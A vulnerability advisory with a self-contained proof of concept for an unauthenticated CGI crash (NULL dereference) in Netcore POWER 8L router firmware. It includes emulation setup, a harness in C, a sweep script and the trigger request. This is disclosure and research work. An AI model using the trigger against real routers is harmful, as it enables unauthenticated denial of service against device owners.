# Netcore POWER 8L

- Vendor: Netcore
- Product: POWER 8L
- Firmware Version: V3.0.8.904
- Vulnerability Type: Unauthenticated NULL Pointer Dereference DoS (CWE-476)

## Overview

`get_wan_type.cgi` is a session-exempt (`perm=255`) action. When an attacker supplies a nonexistent or invalid interface name in `uiname`, the request enters `detect_connect_type(uiname) → nc_uiname2if()`, where a NULL result is dereferenced without adequate validation, crashing the CGI process. This is the same defect family as the previously observed switch-side `nc_uiname2if` `BadVA=0x10` crash pattern.

Reproduction command (QEMU user-mode harness, **not HTTP**):

`CUR_USER_PERM=1 /usr/bin/timeout 8 chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/get_wan_type.cgi 'uiname=AAAAAAAA'`

The source report's request notation is `GET /cgi-bin/cgitest.cgi (action=get_wan_type.cgi) uiname=AAAAAAAA`; the action is supplied as `argv[0]`.

## Vulnerability Details

Call chain:

```text
get_wan_type.cgi → detect_connect_type(uiname) → nc_uiname2if() NULL-result dereference
```

```
handler  0x0041c398  (get_wan_type.cgi)
family   detect_connect_type / nc_uiname2if in libnorouter.so
pattern  inner function returns NULL, then accessed as v0+16 in strcmp -> BadVA=0x10
```

Handler address `0x0041c398`; related components are `detect_connect_type` / `nc_uiname2if` in `libnorouter.so`. The prior report localized the family issue: after the inner function returns NULL, the code still accesses it as `v0+16` in a subsequent `strcmp`, producing the `BadVA=0x10` crash pattern. Length testing showed that invalid `uiname` values from 8 to 4000 bytes all crash, so the root cause is NULL-result handling after an invalid interface name, not a length-based overflow. A valid name (e.g. `WAN1`) continues to the `detect_wan '%s' 2>&1` path, which has separate blacklist and single-quote protections and was assessed as non-injectable.

**Key pitfalls**: ① this is a NULL-result dereference after an invalid interface name, NOT a length overflow — every length 8–4000 crashes, which is itself the evidence; ② a valid name like `WAN1` reaches the `detect_wan '%s' 2>&1` path, which has blacklist and single-quote protections and is non-injectable — do not claim command injection there; ③ the action is passed as `argv[0]` via one `cgitest.cgi` copy per action; ④ the CGI writes its response over fd 31, so use `launcher31`; ⑤ no issue-specific gdb register snapshot was preserved in the source, so none is fabricated here.

## Proof of Concept

Everything needed is below. The harness source, environment setup, sweep script and attack commands are all reproduced; no external file is required.

### Environment setup (self-contained)

Only operate in a local authorised environment (original lab host `192.168.35.137`, user `iotsec-zone` / `iot`). QEMU user-mode harness: rootfs is the FirmAE scratch/5 image mounted at `/tmp/p8lmnt`; run `chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/<action>.cgi '<query>'`.

`launcher31` is the harness that runs a CGI with its response fd on fd 31 and echoes it to stdout. Its original binary is not preserved, but its behaviour (`pipe` → `dup2(fd31)` → `execv`) is fully reproducible with this equivalent C source:

```c
/* launcher31.c - minimal CGI harness: run a CGI with its response fd on fd 31.
 * Equivalent reconstruction of the observed harness behaviour.
 * Compile: gcc -O2 -o launcher31 launcher31.c
 * Install the resulting binary as /launcher31 inside the rootfs.
 */
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>

int main(int argc, char **argv) {
    int p[2];
    if (argc < 2) { fprintf(stderr, "usage: %s <cgi> [query]\n", argv[0]); return 2; }
    if (pipe(p)) { perror("pipe"); return 2; }
    pid_t pid = fork();
    if (pid == 0) {
        close(p[0]);
        if (dup2(p[1], 31) < 0) { perror("dup2"); _exit(127); }
        close(p[1]);
        char *cargv[] = { argv[1], (argc > 2 ? argv[2] : NULL), NULL };
        execv(argv[1], cargv);
        perror("execv"); _exit(127);
    }
    close(p[1]);
    char buf[8192]; ssize_t n;
    while ((n = read(p[0], buf, sizeof buf)) > 0) fwrite(buf, 1, n, stdout);
    close(p[0]);
    int st; waitpid(pid, &st, 0);
    return 0;
}
```

```bash
gcc -O2 -o launcher31 launcher31.c
cp launcher31 /tmp/p8lmnt/launcher31

ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
mkdir -p "$H"
[ -f "$H/get_wan_type.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/get_wan_type.cgi"
```

System-level Web-stack startup (from the source material's appendix A, if needed):

```bash
sudo qemu-system-mipsel -m 384 -M malta -name p8l \
  -kernel /home/iotsec-zone/Tools/FirmAE/binaries/vmlinux.mipsel.4 \
  -drive if=ide,format=raw,file=/home/iotsec-zone/Tools/FirmAE/scratch/5/image.raw \
  -append "root=/dev/sda1 console=ttyS0 nandsim.parts=64,64,64,64,64,64,64,64,64,64 rdinit=/firmadyne/preInit.sh rw debug ignore_loglevel print-fatal-signals=1 FIRMAE_NET=true FIRMAE_NVRAM=true FIRMAE_KERNEL=true FIRMAE_ETC=true user_debug=0 firmadyne.syscall=1" \
  -serial file:/var/tmp/p8l.serial.log -serial unix:/tmp/qemu.p8l.S1,server,nowait \
  -monitor unix:/tmp/qemu.p8l,server,nowait -display none \
  -device e1000,netdev=net0 -netdev tap,id=net0,ifname=tap5_0,script=no -daemonize
# guest: tap5_0=192.168.0.2/24, br0=192.168.0.1
ip link set eth0 up
brctl addif br0 eth0
/firmadyne/busybox setsid /bin/boa -p /web -f /etc/boa.conf </dev/null >/tmp/boa.out 2>&1 &
```

### Helper script — `gwt_sweep.sh` (full source)

```bash
#!/bin/bash
ROOT=/tmp/p8lmnt
for n in 8 64 200 500 1000 2000 4000; do
  A=$(printf 'A%.0s' $(seq 1 $n))
  out=$(CUR_USER_PERM=1 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/get_wan_type.cgi "uiname=$A" 2>&1)
  if echo "$out" | grep -q "signal 11"; then r=SEGV; else r=ok; fi
  echo "len=$n $r"
done
```

### Step 1 — trigger the NULL dereference with an invalid interface name

```bash
ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
[ -f "$H/get_wan_type.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/get_wan_type.cgi"
CUR_USER_PERM=1 /usr/bin/timeout 8 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/get_wan_type.cgi 'uiname=AAAAAAAA'
```

Expected: the current CGI process SIGSEGVs and the connection is reset (dedicated scripts detect `signal 11` and print `SEGV`).

### Step 2 — length sweep

```bash
bash gwt_sweep.sh
```

Expected: the script tests lengths `8 64 200 500 1000 2000 4000`, detects `signal 11` and prints `len=<length> SEGV`; the source report states every length crashed. Since all lengths crash, the cause is NULL-result handling, not a length-based overflow.

## Impact

An unauthenticated attacker can repeatedly crash CGI processes, causing limited denial of service. Crashes across all tested lengths support a NULL-dereference diagnosis rather than a length-based overflow. A related defect exists in the switch main service, but a remote CGI/IPC path to crash that service was not confirmed, so this finding does not claim a high-impact main-service DoS or RCE. For valid interface names, the `detect_wan '%s' 2>&1` path has blacklist and single-quote protections and was assessed as non-injectable. CVSS 3.1 vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`, suggested score **5.3 (Medium)**.

## Reproduction Result

Dynamic user-mode length testing plus static call-chain analysis:

- Minimal payload: `uiname=AAAAAAAA`.
- Tested lengths `8/64/200/500/1000/2000/4000` all crashed; `gwt_sweep.sh` detects `signal 11` as `SEGV`.
- Call chain: `get_wan_type.cgi → detect_connect_type(uiname) → nc_uiname2if()`.
- Family pattern: the prior report records NULL followed by `v0+16` access, producing `BadVA=0x10`.
- Residual: no issue-specific gdb register snapshot was preserved; none is fabricated here. Remote exploitation of the switch main-service path remains unconfirmed. No complete HTTP response body was preserved in the source material. Only local authorised emulation was used; no real device or online service was contacted.
